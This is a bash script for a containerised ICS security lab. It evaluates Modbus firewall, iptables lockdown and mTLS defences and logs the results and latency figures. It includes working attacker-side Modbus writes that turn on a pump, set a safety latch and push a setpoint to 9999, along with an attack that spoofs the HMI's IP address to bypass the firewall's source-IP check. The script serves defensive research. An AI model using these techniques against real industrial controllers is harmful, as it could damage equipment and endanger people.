#!/usr/bin/env bash
set -u
cd ~/ics-mitm-lab || exit 1
OUT=~/ics-mitm-lab/figdata3b; mkdir -p "$OUT"; : > "$OUT/MANIFEST.txt"
NET=ics-mitm-lab_ics_net
PLC=172.20.0.10; HMI=172.20.0.20; ATT=172.20.0.30
REG_PUMP=1; REG_SETPOINT=3; REG_SAFETY=4
FWC=$(docker ps -qf name=modbusfw | head -1)
MCC=$(docker ps -qf name=mtls-client | head -1)
FWIP=$(docker inspect -f '{{(index .NetworkSettings.Networks "'"$NET"'").IPAddress}}' "$FWC" 2>/dev/null)
MCIP=$(docker inspect -f '{{(index .NetworkSettings.Networks "'"$NET"'").IPAddress}}' "$MCC" 2>/dev/null)
echo "FWIP=$FWIP  MCIP=$MCIP" | tee "$OUT/_setup.txt"; echo "_setup.txt" >> "$OUT/MANIFEST.txt"
att_write () {
  docker compose exec -T attacker python3 - "$1" "$2" "$3" "$4" <<'PY'
import sys
from pymodbus.client import ModbusTcpClient as M
ip,reg,val,label=sys.argv[1],int(sys.argv[2]),int(sys.argv[3]),sys.argv[4]
c=M(ip,port=502,timeout=3)
if not c.connect(): print(f"{label}: target={ip} CONNECT_FAILED"); sys.exit(0)
r=c.write_register(reg,val)
print(f"{label}: target={ip} reg={reg} val={val} isError={r.isError()}"); c.close()
PY
}
( echo "[B1] firewall bypass test"
  echo "-- attacker -> FIREWALL ($FWIP): should be BLOCKED --"
  att_write "$FWIP" "$REG_PUMP" 1 "via_fw_pump_on"
  att_write "$FWIP" "$REG_SAFETY" 1 "via_fw_safety_latch"
  att_write "$FWIP" "$REG_SETPOINT" 9999 "via_fw_setpoint_9999"
  echo "-- attacker -> PLC DIRECT ($PLC): should SUCCEED (bypass) --"
  att_write "$PLC" "$REG_PUMP" 1 "direct_pump_on"
) > "$OUT/b1_bypass.txt" 2>&1; echo "b1_bypass.txt" >> "$OUT/MANIFEST.txt"
docker compose exec -T plc python3 -c 'from pymodbus.client import ModbusTcpClient as M;c=M("127.0.0.1",port=502,timeout=3);c.connect();c.write_register(1,0);c.write_register(4,0);c.close()' 2>/dev/null
( echo "[B2] close plaintext PLC port to all but firewall/mtls-server"
  MSIP=$(docker inspect -f '{{(index .NetworkSettings.Networks "'"$NET"'").IPAddress}}' "$(docker ps -qf name=mtls-server|head -1)" 2>/dev/null)
  echo "allow only FWIP=$FWIP mtls-server=$MSIP"
  docker compose exec -T plc sh -c "iptables -F 2>/dev/null; iptables -A INPUT -p tcp --dport 502 -s $FWIP -j ACCEPT; [ -n '$MSIP' ] && iptables -A INPUT -p tcp --dport 502 -s $MSIP -j ACCEPT; iptables -A INPUT -p tcp --dport 502 -s 127.0.0.1 -j ACCEPT; iptables -A INPUT -p tcp --dport 502 -j DROP" 2>&1 && echo "iptables applied" || echo "iptables NOT available (skip)"
  echo "-- attacker -> PLC direct should now FAIL --"
  att_write "$PLC" "$REG_PUMP" 1 "direct_after_lock"
  echo "-- HMI -> firewall should still WORK --"
  docker compose exec -T hmi python3 -c 'from pymodbus.client import ModbusTcpClient as M;c=M("'"$FWIP"'",port=502,timeout=3);print("hmi_via_fw_read_ok:",c.connect() and not c.read_holding_registers(0,count=1).isError());c.close()' 2>&1
  docker compose exec -T plc sh -c "iptables -F" 2>/dev/null && echo "iptables restored"
) > "$OUT/b2_closed.txt" 2>&1; echo "b2_closed.txt" >> "$OUT/MANIFEST.txt"
( echo "[B6] mTLS evaluation"
  echo "-- PLC plaintext 502 still reachable directly? --"
  att_write "$PLC" "$REG_PUMP" 1 "direct_plaintext_under_mtls"
  echo "-- certless TLS handshake to mtls-server:5443 (expect rejected) --"
  docker compose exec -T attacker sh -c "command -v openssl >/dev/null && echo | timeout 6 openssl s_client -connect mtls-server:5443 2>&1 | grep -iE 'verify|handshake|alert|certificate|refused' | head -5 || echo 'openssl not in attacker image'"
  docker compose exec -T plc python3 -c 'from pymodbus.client import ModbusTcpClient as M;c=M("127.0.0.1",port=502,timeout=3);c.connect();c.write_register(1,0);c.close()' 2>/dev/null
) > "$OUT/b6_mtls.txt" 2>&1; echo "b6_mtls.txt" >> "$OUT/MANIFEST.txt"
( echo "[B11] 4-way latency"
  docker rm -f pt_proxy >/dev/null 2>&1
  docker run -d --name pt_proxy --network "$NET" alpine/socat TCP-LISTEN:502,fork,reuseaddr TCP:$PLC:502 >/dev/null 2>&1
  sleep 3
  PTIP=$(docker inspect -f '{{(index .NetworkSettings.Networks "'"$NET"'").IPAddress}}' pt_proxy 2>/dev/null)
  echo "direct=$PLC passthrough=$PTIP firewall=$FWIP mtls=$MCIP"
  docker compose exec -T -e D="$PLC" -e P="$PTIP" -e F="$FWIP" -e MC="$MCIP" hmi python3 - <<'PY'
import os,time,statistics
from pymodbus.client import ModbusTcpClient as M
def bench(ip,n=150):
    c=M(ip,port=502,timeout=5)
    try:
        if not c.connect(): return None
        if c.read_holding_registers(0,count=1).isError(): return None
        t=time.perf_counter()
        for _ in range(n):
            if c.read_holding_registers(0,count=1).isError(): return None
        return (time.perf_counter()-t)/n*1000.0
    finally:
        try: c.close()
        except: pass
tg=[("direct",os.environ["D"])]
if os.environ.get("P"):  tg.append(("passthrough",os.environ["P"]))
if os.environ.get("F"):  tg.append(("firewall",os.environ["F"]))
if os.environ.get("MC"): tg.append(("mtls",os.environ["MC"]))
print("layer,run,ms"); res={}
for nm,ip in tg:
    xs=[]; tries=0
    while len(xs)<10 and tries<40:
        tries+=1; v=bench(ip)
        if v is None: time.sleep(1); continue
        print("%s,%d,%.4f"%(nm,len(xs),v)); xs.append(v)
    if xs: res[nm]=xs
print("# summary:")
for nm,xs in res.items():
    xs2=sorted(xs); p95=xs2[int(0.95*(len(xs2)-1))]
    print("# %s mean=%.3f std=%.3f p95=%.3f n=%d"%(nm,statistics.mean(xs),statistics.pstdev(xs),p95,len(xs)))
PY
  docker rm -f pt_proxy >/dev/null 2>&1
) > "$OUT/b11_latency4.csv" 2>&1; echo "b11_latency4.csv" >> "$OUT/MANIFEST.txt"
( echo "[B3] spoofed-HMI through firewall (source-IP auth bypass)"
  echo "stopping HMI to free $HMI ..."; docker stop ics-mitm-lab-hmi-1 >/dev/null 2>&1; sleep 2
  echo "-- client AS HMI_IP ($HMI) -> firewall ($FWIP) --"
  docker run --rm --network "$NET" --ip "$HMI" ics-mitm-lab-attacker python3 - "$FWIP" <<'PY' 2>&1
import sys
from pymodbus.client import ModbusTcpClient as M
ip=sys.argv[1]; c=M(ip,port=502,timeout=3)
if not c.connect(): print("CONNECT_FAILED"); sys.exit(0)
print("spoofed_hmi_pump_on isError:", c.write_register(1,1).isError())
print("spoofed_hmi_safety_latch isError:", c.write_register(4,1).isError(),"(expect True)")
print("spoofed_hmi_setpoint_9999 isError:", c.write_register(3,9999).isError(),"(expect True)")
c.close()
PY
  echo "restoring HMI ..."; docker start ics-mitm-lab-hmi-1 >/dev/null 2>&1; sleep 3
  docker compose exec -T plc python3 -c 'from pymodbus.client import ModbusTcpClient as M;c=M("127.0.0.1",port=502,timeout=3);c.connect();c.write_register(1,0);c.write_register(4,0);c.close()' 2>/dev/null
  echo "HMI restarted."
) > "$OUT/b3_spoofed_hmi.txt" 2>&1; echo "b3_spoofed_hmi.txt" >> "$OUT/MANIFEST.txt"
docker start ics-mitm-lab-hmi-1 >/dev/null 2>&1
echo "=== run_v2 done $(date -u) ===" | tee -a "$OUT/MANIFEST.txt"
ls -1 "$OUT"
